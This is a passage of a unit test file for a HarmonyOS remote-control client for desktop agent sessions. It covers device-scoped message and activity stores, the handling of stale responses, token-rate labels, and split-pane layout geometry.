      expect(store.isSessionRunning('same-session', 'desktop-a')).assertEqual(false);
      expect(store.isSessionRunning('same-session', 'desktop-b')).assertEqual(false);

      const deviceBData: Record<string, Object> = {};
      deviceBData['text'] = '桌面 B 正在运行';
      const deviceBEvent: Record<string, Object> = {};
      deviceBEvent['type'] = 'text';
      deviceBEvent['data'] = deviceBData;
      store.handleMakerEvent('same-session', deviceBEvent, '', 'desktop-b');
      expect(store.getMessagesWithStreaming('same-session', 'desktop-a').length).assertEqual(0);
      expect(store.getMessagesWithStreaming('same-session', 'desktop-b').length).assertEqual(1);
      expect(store.isSessionStreaming('same-session', 'desktop-b')).assertEqual(true);
    });

    it('dropsLateAroundResponseAfterSwitchingTheSameSessionToAnotherDevice', 0, async () => {
      const client = new DeferredAroundTestClient();
      const store = new MessageStore();
      store.attach(client);
      expect(await store.openSession('desktop-a', 'around-session')).assertEqual(true);

      const locating = store.loadAroundClientId(
        'desktop-a', 'around-session', 'late-around-message', 20);
      await client.aroundStarted;
      expect(await store.openSession('desktop-b', 'around-session')).assertEqual(true);

      const stale: Record<string, Object> = {};
      stale['id'] = 'late-around-message';
      stale['clientId'] = 'late-around-message';
      stale['sessionId'] = 'around-session';
      stale['role'] = 'assistant';
      stale['content'] = '旧设备定位结果';
      stale['createdAt'] = '2026-08-27T11:00:00.000Z';
      client.aroundResponse.resolve(successfulInvokeEnvelope([stale]));

      expect(await locating).assertEqual(false);
      expect(store.getMessages('around-session', 'desktop-b').length).assertEqual(0);
      expect(store.hasMessageClientId(
        'around-session', 'late-around-message', 'desktop-b')).assertEqual(false);
    });

    it('dropsLateAroundResponseAfterSwitchingBackToSameDevice', 0, async () => {
      const client = new DeferredAroundTestClient();
      const store = new MessageStore();
      store.attach(client);
      expect(await store.openSession('desktop-a', 'around-same-device-session')).assertEqual(true);

      const locating = store.loadAroundClientId(
        'desktop-a', 'around-same-device-session', 'late-around-same-device-message', 20);
      await client.aroundStarted;
      expect(await store.openSession('desktop-b', 'around-same-device-session')).assertEqual(true);
      expect(await store.openSession('desktop-a', 'around-same-device-session')).assertEqual(true);

      const stale: Record<string, Object> = {};
      stale['id'] = 'late-around-same-device-message';
      stale['clientId'] = 'late-around-same-device-message';
      stale['sessionId'] = 'around-same-device-session';
      stale['role'] = 'assistant';
      stale['content'] = '同设备旧定位结果';
      stale['createdAt'] = '2026-08-27T11:01:00.000Z';
      client.aroundResponse.resolve(successfulInvokeEnvelope([stale]));

      expect(await locating).assertEqual(false);
      expect(store.getMessages('around-same-device-session', 'desktop-a').length).assertEqual(0);
      expect(store.hasMessageClientId(
        'around-same-device-session', 'late-around-same-device-message', 'desktop-a'))
        .assertEqual(false);
    });

    // Unit: the production paging path must retain its before cursor and merge an
    // authoritative tail push even when the first page's response exceeds the cap.
    it('retries a smaller older page despite an authoritative tail push', 0, async () => {
      const client = new OversizedHistoryTestClient();
      const store = new MessageStore();
      const deviceId = 'paging-device';
      const sessionId = 'paging-session';
      store.attach(client);
      expect(await store.openSession(deviceId, sessionId)).assertTrue();
      client.onOversized = (): void => {
        const payload: Record<string, Object> = {};
        payload['sessionId'] = sessionId;
        payload['message'] = OversizedHistoryTestClient.row('new-tail', '15');
        store.handleSessionPush(deviceId, 'local-db:messages:created', payload);
      };
      expect(await store.loadOlder(deviceId, sessionId)).assertEqual(1);
      expect(client.limits.length).assertEqual(3);
      expect(client.limits[2] < client.limits[1]).assertTrue();
      expect(client.cursors[1]).assertEqual('initial');
      expect(client.cursors[2]).assertEqual('initial');
      expect(store.getMessages(sessionId).map((row: RemoteMessage): string => row.id).join(','))
        .assertEqual('older,initial,new-tail');
    });

    it('dropsLateRecoveryWindowAfterConnectionGenerationChanges', 0, async () => {
      const client = new RecoveryTestClient();
      const store = new MessageStore();
      store.attach(client);
      expect(await store.openSession('device-recovery', 'recovery-session')).assertEqual(true);

      const healing = store.resubscribeAndHeal('device-recovery', 'recovery-session');
      await client.historyStarted;
      store.invalidateLiveTailTrust();

      const staleRow: Record<string, Object> = {};
      staleRow['id'] = 'stale-recovery-row';
      staleRow['clientId'] = 'stale-recovery-row';
      staleRow['sessionId'] = 'recovery-session';
      staleRow['role'] = 'assistant';
      staleRow['content'] = '旧连接返回的消息';
      staleRow['createdAt'] = '2026-08-27T10:00:00.000Z';
      const staleRows: Object[] = [staleRow];
      client.staleHistory.resolve(successfulInvokeEnvelope(staleRows));
      await healing;

      expect(store.getMessages('recovery-session').length).assertEqual(0);
      expect(store.isSessionOpen('recovery-session')).assertEqual(true);
    });

    it('singleFlightsActiveRefreshAndDropsItAfterDeviceInvalidation', 0, async () => {
      const client = new ActiveSnapshotTestClient();
      const store = new TaskStore();
      store.attach(client);

      const device = new DeviceView();
      device.deviceId = 'active-device';
      device.name = 'Active desktop';
      device.platform = 'darwin';
      device.online = true;
      device.remoteControlKnown = true;
      device.remoteControlEnabled = true;
      store.mergeServerDevices([device]);

      const session = new RemoteSession();
      session.id = 'active-session';
      session.status = 'active';
      store.upsertSession(device.deviceId, session);

      const first = store.refreshActiveSessions(device.deviceId);
      const second = store.refreshActiveSessions(device.deviceId);
      expect(client.activeCalls).assertEqual(1);

      const disabled = new DeviceView();
      disabled.deviceId = device.deviceId;
      disabled.name = device.name;
      disabled.platform = device.platform;
      // 保持在线但撤销远程控制，避免 mergeServerDevices 的旧离线快照保护掩盖撤权。
      disabled.online = true;
      disabled.remoteControlKnown = true;
      disabled.remoteControlEnabled = false;
      store.mergeServerDevices([disabled]);

      const staleActivity: Record<string, Object> = {};
      staleActivity['sessionId'] = session.id;
      staleActivity['phase'] = 'running';
      store.handleSessionsPush(device.deviceId, DlChannels.SESSION_ACTIVITY, staleActivity);
      expect(store.getLiveActivity(session.id, device.deviceId) === null).assertEqual(true);

      const activeRow: Record<string, Object> = {};
      activeRow['sessionId'] = session.id;
      activeRow['isTurnRunning'] = true;
      client.activeResponse.resolve(successfulInvokeEnvelope([activeRow]));
      await first;
      await second;

      expect(store.getSessions(device.deviceId).length).assertEqual(0);
      expect(store.getLiveActivity(session.id, device.deviceId) === null).assertEqual(true);
    });

    it('reconcilesOmittedInactiveSessionsFromTheActiveSnapshot', 0, async () => {
      const client = new ActiveSnapshotTestClient();
      const store = new TaskStore();
      store.attach(client);

      const device = new DeviceView();
      device.deviceId = 'active-device-2';
      device.name = 'Active desktop 2';
      device.platform = 'darwin';
      device.online = true;
      device.remoteControlKnown = true;
      device.remoteControlEnabled = true;
      store.mergeServerDevices([device]);

      const session = new RemoteSession();
      session.id = 'active-session-2';
      session.status = 'active';
      store.upsertSession(device.deviceId, session);
      const activity: Record<string, Object> = {};
      activity['sessionId'] = session.id;
      activity['phase'] = 'running';
      activity['attention'] = false;
      store.handleSessionsPush(device.deviceId, DlChannels.SESSION_ACTIVITY, activity);
      expect(store.getLiveActivity(session.id, device.deviceId) === null).assertEqual(false);

      const response: Record<string, Object> = {};
      response['format'] = 'active-sessions-v2';
      response['sessions'] = new Array<Object>();
      client.activeResponse.resolve(successfulInvokeEnvelope(response));
      await store.refreshActiveSessions(device.deviceId);

      expect(client.activeCalls).assertEqual(1);
      expect(store.getLiveActivity(session.id, device.deviceId) === null).assertEqual(true);
    });

    it('does not restore acknowledged error activity from a snapshot', 0, async () => {
      const store = new TaskStore();
      const client = new ActiveSnapshotTestClient();
      store.attach(client);
      const deviceId = 'snapshot-device';
      const session = new RemoteSession();
      session.id = 'partner-task';
      store.upsertSession(deviceId, session);
      const activity: Record<string, Object> = {};
      activity['sessionId'] = session.id;
      activity['phase'] = 'error';
      activity['attention'] = true;
      store.handleSessionsPush(deviceId, DlChannels.SESSION_ACTIVITY, activity);
      expect(store.getLiveActivity(session.id, deviceId)?.attention).assertTrue();
      store.clearReadAttention(deviceId, session.id);
      const row: Record<string, Object> = {};
      row['sessionId'] = session.id;
      row['isTurnRunning'] = false;
      row['activityPhase'] = 'error';
      row['activityAttention'] = false;
      const response: Record<string, Object> = {};
      response['format'] = 'active-sessions-v2';
      response['sessions'] = [row];
      client.activeResponse.resolve(successfulInvokeEnvelope(response));
      await store.refreshActiveSessions(deviceId);
      expect(store.getLiveActivity(session.id, deviceId) === null).assertTrue();
    });

    it('drops missing terminal attention only for a complete snapshot and preserves newer activity', 0, async () => {
      const store = new TaskStore();
      const client = new ActiveSnapshotTestClient();
      store.attach(client);
      const device = 'snapshot-device';
      const ids = ['omitted', 'newer'];
      for (const id of ids) {
        const session = new RemoteSession();
        session.id = id;
        store.upsertSession(device, session);
      }
      const announce = (sessionId: string): void => {
        const raw: Record<string, Object> = {};
        raw['sessionId'] = sessionId;
        raw['phase'] = 'completed';
        raw['attention'] = true;
        store.handleSessionsPush(device, DlChannels.SESSION_ACTIVITY, raw);
      };
      announce('omitted');
      client.activeResponse.resolve(successfulInvokeEnvelope([]));
      await store.refreshActiveSessions(device);
      expect(store.getLiveActivity('omitted', device)?.attention).assertTrue();
      const completeClient = new ActiveSnapshotTestClient();
      store.attach(completeClient);
      const response: Record<string, Object> = {};
      response['format'] = 'active-sessions-v2';
      response['sessions'] = [];
      const refresh = store.refreshActiveSessions(device);
      announce('newer');
      completeClient.activeResponse.resolve(successfulInvokeEnvelope(response));
      await refresh;
      expect(store.getLiveActivity('omitted', device) === null).assertTrue();
      expect(store.getLiveActivity('newer', device)?.attention).assertTrue();
    });

    it('keepsIdenticalSessionIdsAndActivityScopedAcrossDevices', 0, () => {
      const store = new TaskStore();
      const deviceA = new DeviceView();
      deviceA.deviceId = 'activity-device-a';
      deviceA.name = 'Activity desktop A';
      deviceA.platform = 'darwin';
      deviceA.online = true;
      deviceA.remoteControlKnown = true;
      deviceA.remoteControlEnabled = true;
      const deviceB = new DeviceView();
      deviceB.deviceId = 'activity-device-b';
      deviceB.name = 'Activity desktop B';
      deviceB.platform = 'darwin';
      deviceB.online = true;
      deviceB.remoteControlKnown = true;
      deviceB.remoteControlEnabled = true;
      store.mergeServerDevices([deviceA, deviceB]);

      const sessionA = new RemoteSession();
      sessionA.id = 'same-session-id';
      sessionA.status = 'active';
      const sessionB = new RemoteSession();
      sessionB.id = sessionA.id;
      sessionB.status = 'active';
      store.upsertSession(deviceA.deviceId, sessionA);
      store.upsertSession(deviceB.deviceId, sessionB);

      const activityA: Record<string, Object> = {};
      activityA['sessionId'] = sessionA.id;
      activityA['phase'] = 'running';
      const activityB: Record<string, Object> = {};
      activityB['sessionId'] = sessionB.id;
      activityB['phase'] = 'running';
      store.handleSessionsPush(deviceA.deviceId, DlChannels.SESSION_ACTIVITY, activityA);
      store.handleSessionsPush(deviceB.deviceId, DlChannels.SESSION_ACTIVITY, activityB);

      expect(store.getLiveActivity(sessionA.id, deviceA.deviceId) === null).assertEqual(false);
      expect(store.getLiveActivity(sessionB.id, deviceB.deviceId) === null).assertEqual(false);

      const revokedA = new DeviceView();
      revokedA.deviceId = deviceA.deviceId;
      revokedA.name = deviceA.name;
      revokedA.platform = deviceA.platform;
      revokedA.online = true;
      revokedA.remoteControlKnown = true;
      revokedA.remoteControlEnabled = false;
      store.mergeServerDevices([revokedA, deviceB]);
      expect(store.getLiveActivity(sessionA.id, deviceA.deviceId) === null).assertEqual(true);
      expect(store.getLiveActivity(sessionB.id, deviceB.deviceId) === null).assertEqual(false);
    });

    it('keepsReliableGenerationMetricsAndClearsThemAtTheNextTurn', 0, () => {
      const store = new MessageStore();
      const liveData: Record<string, Object> = {};
      liveData['isRunning'] = true;
      liveData['outputTokens'] = 40;
      liveData['generationDurationMs'] = 800;
      liveData['generationActive'] = true;
      liveData['generationReliable'] = true;
      liveData['status'] = 'Generating';
      const live: Record<string, Object> = {};
      live['type'] = 'status';
      live['data'] = liveData;
      store.handleMakerEvent('generation-1', live);

      const running = store.getGenerationStatus('generation-1');
      expect(running.isRunning).assertEqual(true);
      expect(running.outputTokens).assertEqual(40);
      expect(running.generationDurationMs).assertEqual(800);
      expect(running.generationActive).assertEqual(true);
      expect(running.generationReliable).assertEqual(true);
      expect(generationStatusLabel(running)).assertEqual('50 tok/s');

      const continuedData: Record<string, Object> = {};
      continuedData['isRunning'] = false;
      const continued: Record<string, Object> = {};
      continued['type'] = 'status';
      continued['data'] = continuedData;
      continued['turnContinuationId'] = 2;
      store.handleMakerEvent('generation-1', continued);
      expect(store.getGenerationStatus('generation-1').isRunning).assertEqual(true);
      expect(store.getGenerationStatus('generation-1').outputTokens).assertEqual(40);

      const completedData: Record<string, Object> = {};
      completedData['isRunning'] = false;
      const completed: Record<string, Object> = {};
      completed['type'] = 'status';
      completed['data'] = completedData;
      store.handleMakerEvent('generation-1', completed);
      const finished = store.getGenerationStatus('generation-1');
      expect(finished.isRunning).assertEqual(false);
      expect(finished.generationActive).assertEqual(false);
      expect(finished.outputTokens).assertEqual(40);
      expect(generationStatusLabel(finished)).assertEqual('');

      const nextTurnData: Record<string, Object> = {};
      nextTurnData['isRunning'] = true;
      nextTurnData['status'] = 'Thinking';
      const nextTurn: Record<string, Object> = {};
      nextTurn['type'] = 'status';
      nextTurn['data'] = nextTurnData;
      store.handleMakerEvent('generation-1', nextTurn);
      const reset = store.getGenerationStatus('generation-1');
      expect(reset.outputTokens).assertEqual(0);
      expect(reset.generationDurationMs).assertEqual(0);
      expect(reset.generationActive).assertEqual(false);
      expect(reset.generationReliable).assertEqual(true);
      expect(generationStatusLabel(reset)).assertEqual('');
    });

    it('fallsBackToCumulativeTokensWhenGenerationIsUnreliable', 0, () => {
      const status = new SessionGenerationStatus();
      status.isRunning = true;
      status.outputTokens = 1250;
      status.generationDurationMs = 500;
      status.generationActive = true;
      status.generationReliable = false;
      expect(generationStatusLabel(status)).assertEqual('1.25K tokens');

      status.generationReliable = true;
      status.generationActive = false;
      expect(generationStatusLabel(status)).assertEqual('1.25K tokens');
    });

    it('surfacesManagedToolResultImagesOutsideWorkGroup', 0, () => {
      const user = new RemoteMessage();
      user.id = 'user-media';
      user.role = 'user';
      user.content = '生成截图';

      const tool = new RemoteMessage();
      tool.id = 'tool-media';
      tool.role = 'tool_use';
      tool.toolUseId = 'use-media';
      const toolContent: Record<string, Object> = {};
      toolContent['toolUseId'] = 'use-media';
      toolContent['toolName'] = 'image_generate';
      toolContent['input'] = '{}';
      tool.content = toolContent;

      const result = new RemoteMessage();
      result.id = 'result-media';
      result.role = 'tool_result';
      result.toolUseId = 'use-media';
      result.content = JSON.stringify({
        xdt_image_urls: ['xdt-image://art/a.png', 'cindy-media://blobs/b.png'],
      });

      const answer = new RemoteMessage();
      answer.id = 'answer-media';
      answer.role = 'assistant';
      answer.content = '已生成';

      const items = buildRenderItems([user, tool, result, answer]);
      let media: RenderToolMediaItem | undefined = undefined;
      for (let i = 0; i < items.length; i++) {
        if (items[i].type === 'tool_media') media = items[i] as RenderToolMediaItem;
      }
      expect(media !== undefined).assertEqual(true);
      expect(media?.images.length).assertEqual(2);
      expect(media?.images[0].url).assertEqual('xdt-image://art/a.png');
    });

    it('settlesUnfinishedToolsOutsideTheActiveTail', 0, () => {
      const firstUser = new RemoteMessage();
      firstUser.id = 'user-1';
      firstUser.role = 'user';
      firstUser.content = 'first turn';

      const oldTool = new RemoteMessage();
      oldTool.id = 'tool-old';
      oldTool.role = 'tool_use';
      const oldToolContent: Record<string, Object> = {};
      oldToolContent['toolUseId'] = 'old-use';
      oldToolContent['toolName'] = 'Read';
      oldTool.content = oldToolContent;

      const secondUser = new RemoteMessage();
      secondUser.id = 'user-2';
      secondUser.role = 'user';
      secondUser.content = 'second turn';

      const activeTool = new RemoteMessage();
      activeTool.id = 'tool-active';
      activeTool.role = 'tool_use';
      const activeToolContent: Record<string, Object> = {};
      activeToolContent['toolUseId'] = 'active-use';
      activeToolContent['toolName'] = 'Bash';
      activeTool.content = activeToolContent;

      const items = buildRenderItems([firstUser, oldTool, secondUser, activeTool], true);
      const oldWork = items[1] as RenderWorkGroupItem;
      const activeWork = items[3] as RenderWorkGroupItem;
      const oldGroup = oldWork.children[0] as RenderToolGroupItem;
      const activeGroup = activeWork.children[0] as RenderToolGroupItem;

      expect(oldGroup.tools[0].hasResult).assertEqual(true);
      expect(activeGroup.tools[0].hasResult).assertEqual(false);
      expect(activeWork.isStreaming).assertEqual(true);
    });

    it('parsesComposerContextSessionAndGoalState', 0, () => {
      const rawSession: Record<string, Object> = {};
      rawSession['id'] = 'session-1';
      rawSession['planModeEnabled'] = true;
      const session = parseSession(rawSession);

      const rawGoal: Record<string, Object> = {};
      rawGoal['sessionId'] = 'session-1';
      rawGoal['status'] = 'active';
      rawGoal['objective'] = 'Finish the Harmony composer';
      rawGoal['turnsUsed'] = 4;
      rawGoal['tokensUsed'] = 1200;
      rawGoal['maxTurns'] = 12;
      rawGoal['noProgressLimit'] = 3;
      const goal = parseGoalModeState(rawGoal);

      expect(session.planModeEnabled).assertEqual(true);
      expect(goal?.currentTurns).assertEqual(4);
      expect(goal?.cumulativeTokens).assertEqual(1200);
      expect(goal?.maxTurns).assertEqual(12);
      expect(goal?.budgetTokens).assertEqual(-1);
    });

    it('keepsGoalStatusScopedToItsSourceDevice', 0, () => {
      const store = new GoalStore();
      const activeGoal: Record<string, Object> = {};
      activeGoal['status'] = 'active';
      activeGoal['objective'] = '来自 A';
      const activePush: Record<string, Object> = {};
      activePush['sessionId'] = 'same-goal-session';
      activePush['goal'] = activeGoal;
      store.handleStatusChanged(activePush, 'desktop-a');

      const pausedGoal: Record<string, Object> = {};
      pausedGoal['status'] = 'paused';
      pausedGoal['objective'] = '来自 B';
      const pausedPush: Record<string, Object> = {};
      pausedPush['sessionId'] = 'same-goal-session';
      pausedPush['goal'] = pausedGoal;
      store.handleStatusChanged(pausedPush, 'desktop-b');

      expect(store.getState('same-goal-session', 'desktop-a')?.status).assertEqual('active');
      expect(store.getState('same-goal-session', 'desktop-b')?.status).assertEqual('paused');
      expect(store.getState('same-goal-session', 'desktop-a')?.objective).assertEqual('来自 A');
    });

    // Unit. The existing list/detail geometry does not protect the separate Lead/Worker divider.
    // A drag to either edge must preserve both readable panes, including at the smallest split width.
    it('clamps the worker divider so either drag direction leaves both panes visible', 0, () => {
      expect(orcaLeadPaneWidth(800, 0.6)).assertEqual(480);
      expect(orcaLeadPaneWidth(800, 0.2)).assertEqual(320);
      expect(orcaLeadPaneWidth(640, 0.8)).assertEqual(320);
    });

    // Unit, Harmony UI audit P1-11. Existing pointer geometry does not cover discrete keyboard
    // or menu actions. A width one vp from the edge must stop at the edge, not snap to full-pane.
    it('resizes the splitter in discrete steps without overshooting either pane', 0, () => {
      expect(splitHandleStep(330, 300, 420, 'widen')).assertEqual(346);
      expect(splitHandleStep(301, 300, 420, 'narrow')).assertEqual(300);
      expect(splitHandleStep(419, 300, 420, 'widen')).assertEqual(420);
      expect(splitHandleStep(330, 300, 420, 'minimum')).assertEqual(300);
      expect(splitHandleStep(330, 300, 420, 'maximum')).assertEqual(420);
      expect(splitHandleStep(330, 420, 300, 'widen')).assertEqual(330);
    });

    // Unit: the old arrow tests allowed both endpoints to drift on a half drag.
    // Sample the actual Path at 2px/vp to cover anchoring, direction and display density.
    it('pins both endpoints and bows into the dragged pane', 0, () => {
      const overruns: number[] = [-60, -44, -30, 0, 16, 23, 30, 44, 60];
      const midpointOffsets: number[] = [-20, -20, -10, 0, 0, 5, 10, 20, 20];
      overruns.forEach((overrun: number, index: number): void => {
        const progress = splitHandlePreviewProgress(overrun, false);
        const path = splitHandlePath(progress, 22, 2).split(' ');
        expect(path[0]).assertEqual('M');
        expect(path[3]).assertEqual('Q');
        expect(Number(path[1])).assertEqual(44);
        expect(Number(path[6])).assertEqual(44);
        expect(Number(path[2])).assertEqual(16);
        expect(Number(path[5])).assertEqual(80);
        expect(Number(path[7])).assertEqual(144);
        expect((Number(path[4]) - 44) / 4).assertEqual(midpointOffsets[index]);
      });
    });

    // Unit: on reduced motion the first threshold frame changes both the color and the shape.
    it('snaps the reduced-motion arc and accent at the same threshold', 0, () => {
      for (const sign of [-1, 1]) {
        expect(splitHandlePreviewProgress(sign * 43, true)).assertEqual(0);
        expect(splitHandleAtThreshold(sign * 43)).assertFalse();
        expect(splitHandlePreviewProgress(sign * 44, true)).assertEqual(sign);
        expect(splitHandleAtThreshold(sign * 44)).assertTrue();
      }
      expect(splitHandlePreviewProgress(Number.NaN, false)).assertEqual(0);
    });

    // Unit: the minimum jitter sequence 43→44→43→44 must produce a single vibration.
    it('only rearms split handle haptics after retreat', 0, () => {
      const gate = new SplitHandleHapticGate();
      expect(gate.update(43)).assertFalse();
      expect(gate.update(44)).assertTrue();
      expect(gate.update(43)).assertFalse();
      expect(gate.update(44)).assertFalse();
      expect(gate.update(40)).assertFalse();
      expect(gate.update(44)).assertTrue();
      expect(gate.update(-44)).assertTrue();
    });

    // Unit, 20ac940e8c. Existing split tests start after side avoidance is resolved.
    // The smallest regression input has one 32vp right edge and no left edge:
    // the visible foreground must not reserve matching space on the left.
    it('usesStandardPageInsetsOnlyForWideSingleConversationPanes', 0, () => {
      expect(isWideSingleTaskPane(820, false)).assertTrue();
      expect(isWideSingleTaskPane(940, false)).assertTrue();
      expect(isWideSingleTaskPane(390, false)).assertFalse();
      expect(isWideSingleTaskPane(680, true)).assertFalse();
    });

    it('does not mirror or double-apply task window edge avoidance', 0, () => {
      // A side-classified rectangle that does not reach the edge is not an outer gutter.
      const noEdge = taskWindowEdgeDepth(900, 600, 842, 100, 32, 48, true);
      expect(noEdge).assertEqual(0);
      expect(taskViewportSideInset(900, 0, 868, 0, false)).assertEqual(0);
      expect(taskViewportSideInset(900, 0, 868, noEdge, true)).assertEqual(0);

      const rightCutout = taskWindowEdgeDepth(900, 600, 868, 100, 32, 48, true);
      expect(taskViewportSideInset(900, 0, 900, 0, false)).assertEqual(0);
      expect(taskViewportSideInset(900, 0, 900, rightCutout, true)).assertEqual(32);
      expect(taskViewportSideInset(900, 0, 868, rightCutout, true)).assertEqual(0);

      const leftSystemBar = taskWindowEdgeDepth(900, 600, 0, 0, 32, 600, false);
      expect(taskViewportSideInset(900, 12, 888, leftSystemBar, false)).assertEqual(20);
      expect(taskViewportSideInset(900, 12, 888, 0, true)).assertEqual(0);
    });

    it('switches between list, detail and full page auxiliary content below 600vp', 0, () => {
      expect(taskPaneLayout({ safeWidth: 599, safeHeight: 600 }).listWidth).assertEqual(599);
      const detail = taskPaneLayout({ safeWidth: 599, safeHeight: 600, detailOpen: true });
      expect(detail.mode).assertEqual('single');
      expect(detail.detailWidth).assertEqual(599);
      expect(detail.listWidth).assertEqual(0);
      const aux = taskPaneLayout({ safeWidth: 459, safeHeight: 672, detailOpen: true, auxOpen: true });
      expect(aux.allowSideBySide).assertFalse();
      expect(aux.detailWidth).assertEqual(0);
      expect(aux.auxWidth).assertEqual(459);
    });

    it('opens two panes at 600vp and three at 840vp with unused space going to detail', 0, () => {
      const narrow = taskPaneLayout({ safeWidth: 600, safeHeight: 600, detailOpen: true });
      expect(narrow.mode).assertEqual('double');
      expect(narrow.listWidth).assertEqual(280);
      expect(narrow.detailWidth).assertEqual(320);
      expect(taskPaneLayout({ safeWidth: 839, safeHeight: 600 }).mode).assertEqual('double');
      const wide = taskPaneLayout({ safeWidth: 840, safeHeight: 600, detailOpen: true });
      expect(wide.mode).assertEqual('triple');
      expect(wide.listWidth).assertEqual(400);
      expect(wide.detailWidth).assertEqual(440);
      expect(wide.auxWidth).assertEqual(0);
      expect(taskSplitDrag(wide, 319, 200).width).assertEqual(420);
      expect(taskSplitDrag(wide, 319, -500).width).assertEqual(260);
    });

    it('retracts only the list when opening auxiliary content in portrait at 665vp', 0, () => {
      const closed = taskPaneLayout({ safeWidth: 665, safeHeight: 940, detailOpen: true });
      expect(closed.mode).assertEqual('double');
      expect(closed.listWidth).assertEqual(345);
      expect(closed.detailWidth).assertEqual(320);
      const open = taskPaneLayout({ safeWidth: 665, safeHeight: 940, detailOpen: true, auxOpen: true });
      expect(open.allowSideBySide).assertTrue();
      expect(open.listWidth).assertEqual(0);
      expect(open.retractedListWidth).assertEqual(closed.listWidth);
      expect(open.detailWidth).assertEqual(333);
      expect(open.auxWidth).assertEqual(332);
    });

    it('fits three panes at 940vp and reserves both minima while dragging or expanding', 0, () => {
      const wide = taskPaneLayout({ safeWidth: 940, safeHeight: 665, detailOpen: true, auxOpen: true, auxListShown: true });
      expect(wide.mode).assertEqual('triple');
      expect(wide.listWidth).assertEqual(300);
      expect(wide.detailWidth).assertEqual(320);
      expect(wide.auxWidth).assertEqual(320);
      expect(taskSplitDrag(wide, 300, 50).width).assertEqual(300);
      const full = taskPaneLayout({ safeWidth: 940, safeHeight: 665, detailOpen: true,
        auxOpen: true, auxListShown: true, auxExpanded: true, requestedListWidth: 260 });
      expect(full.listWidth).assertEqual(260);
      expect(full.detailWidth).assertEqual(0);
      expect(full.auxWidth).assertEqual(680);
      expect(full.allowSideBySide).assertTrue();
    });

    it('drops a pane when the active columns cannot meet their minima', 0, () => {
      const three = taskPaneLayout({ safeWidth: 900, safeHeight: 600, detailOpen: true, auxOpen: true, auxListShown: true });
      expect(three.listWidth).assertEqual(260);
      const two = taskPaneLayout({ safeWidth: 899, safeHeight: 600, detailOpen: true, auxOpen: true, auxListShown: true });
      expect(two.mode).assertEqual('double');
      expect(two.listWidth).assertEqual(0);
      const pair = taskPaneLayout({ safeWidth: 640, safeHeight: 600, detailOpen: true, auxOpen: true, auxListShown: true });
      expect(pair.detailWidth).assertEqual(320);
      expect(pair.auxWidth).assertEqual(320);
      const one = taskPaneLayout({ safeWidth: 639, safeHeight: 600, detailOpen: true, auxOpen: true, auxListShown: true });
      expect(one.mode).assertEqual('single');
      expect(one.auxWidth).assertEqual(639);
      expect(one.allowSideBySide).assertFalse();
    });

    it('keeps explicit list and detail focus separate from automatic auxiliary retraction', 0, () => {
      const list = taskPaneLayout({ safeWidth: 940, safeHeight: 665, detailOpen: true, auxOpen: true, auxListShown: true,
        listFullscreen: true });
      expect(list.listWidth).assertEqual(940);
      expect(list.detailWidth + list.auxWidth).assertEqual(0);
      const detail = taskPaneLayout({ safeWidth: 665, safeHeight: 940, detailOpen: true, listCollapsed: true });
      expect(detail.listWidth).assertEqual(0);
      expect(detail.detailWidth).assertEqual(665);
      const restored = taskPaneLayout({ safeWidth: 665, safeHeight: 940, detailOpen: true, requestedListWidth: 278 });
      expect(restored.listWidth).assertEqual(278);
    });

    it('honors the non keyboard height band when resizing split and floating windows', 0, () => {
      const wide = taskPaneLayout({ safeWidth: 782, safeHeight: 492 });
      expect(wide.mode).assertEqual('double');
      expect(taskDetailKeyboardInset(wide, 300)).assertEqual(300);
      expect(taskDetailKeyboardInset(wide, -1)).assertEqual(0);
      const short = taskPaneLayout({ safeWidth: 940, safeHeight: 479, wasWide: true });
      expect(short.mode).assertEqual('single');
      expect(taskDetailKeyboardInset(short, 320)).assertEqual(0);
      const outer = taskPaneLayout({ safeWidth: 390, safeHeight: 750, detailOpen: true, auxOpen: true });
      expect(taskDetailKeyboardInset(outer, 320)).assertEqual(320);
      const folded = taskPaneLayout({ safeWidth: 390, safeHeight: 750, detailOpen: true });
      expect(taskDetailKeyboardInset(folded, 320)).assertEqual(320);
      const list = taskPaneLayout({ safeWidth: 390, safeHeight: 750 });
      expect(taskDetailKeyboardInset(list, 320)).assertEqual(0);
      expect(taskPaneLayout({ safeWidth: 940, safeHeight: 480, wasWide: true }).mode).assertEqual('triple');
      expect(taskPaneLayout({ safeWidth: 940, safeHeight: 491 }).mode).assertEqual('single');
      expect(taskPaneLayout({ safeWidth: 940, safeHeight: 492 }).mode).assertEqual('triple');
      expect(taskPaneLayout({ safeWidth: 599, safeHeight: 600 }).mode).assertEqual('single');
    });

    it('uses the full width for three panes at 940vp and restores the vertical divider when closed', 0, () => {
      const open = taskPaneLayout({ safeWidth: 940, safeHeight: 665, creaseStart: 465, creaseEnd: 475,
        detailOpen: true, auxOpen: true, auxListShown: true });
      expect(open.mode).assertEqual('triple');
      expect(open.listWidth).assertEqual(300);
      expect(open.detailWidth).assertEqual(320);
      expect(open.auxWidth).assertEqual(320);
      expect(open.naturalDivider).assertFalse();
      expect(open.gapWidth).assertEqual(0);
      const closed = taskPaneLayout({ safeWidth: 940, safeHeight: 665, creaseStart: 465, creaseEnd: 475,
        detailOpen: true });
      expect(closed.listWidth).assertEqual(465);
      expect(closed.gapWidth).assertEqual(10);
      expect(closed.detailWidth).assertEqual(465);
      expect(closed.allowSideBySide).assertTrue();
    });

    it('retracts the list and shares all 740vp across a centered or offset vertical crease', 0, () => {
      for (const start of [365, 190]) {
        const open = taskPaneLayout({ safeWidth: 740, safeHeight: 650, creaseStart: start, creaseEnd: start + 10,
          detailOpen: true, auxOpen: true, auxListShown: true });
        expect(open.mode).assertEqual('double');
        expect(open.listWidth).assertEqual(0);
        expect(open.detailWidth).assertEqual(370);
        expect(open.auxWidth).assertEqual(370);
        expect(open.offsetX).assertEqual(0);
        expect(open.gapWidth).assertEqual(0);
      }
      const narrow = taskPaneLayout({ safeWidth: 639, safeHeight: 650, creaseStart: 315, creaseEnd: 325,
        detailOpen: true, auxOpen: true, auxListShown: true });
      expect(narrow.mode).assertEqual('single');
      expect(narrow.auxWidth).assertEqual(639);
    });

    it('reserves an unusable vertical crease and confines half folded content to a usable side', 0, () => {
      const vertical = taskPaneLayout({ safeWidth: 610, safeHeight: 800, creaseStart: 260, creaseEnd: 270 });
      expect(vertical.naturalDivider).assertTrue();
      expect(vertical.listWidth).assertEqual(260);
      expect(vertical.gapWidth).assertEqual(10);
      expect(vertical.detailWidth).assertEqual(340);
      const short = taskPaneLayout({ safeWidth: 609, safeHeight: 800, creaseStart: 260, creaseEnd: 270 });
      expect(short.mode).assertEqual('single');
      expect(short.offsetX).assertEqual(270);
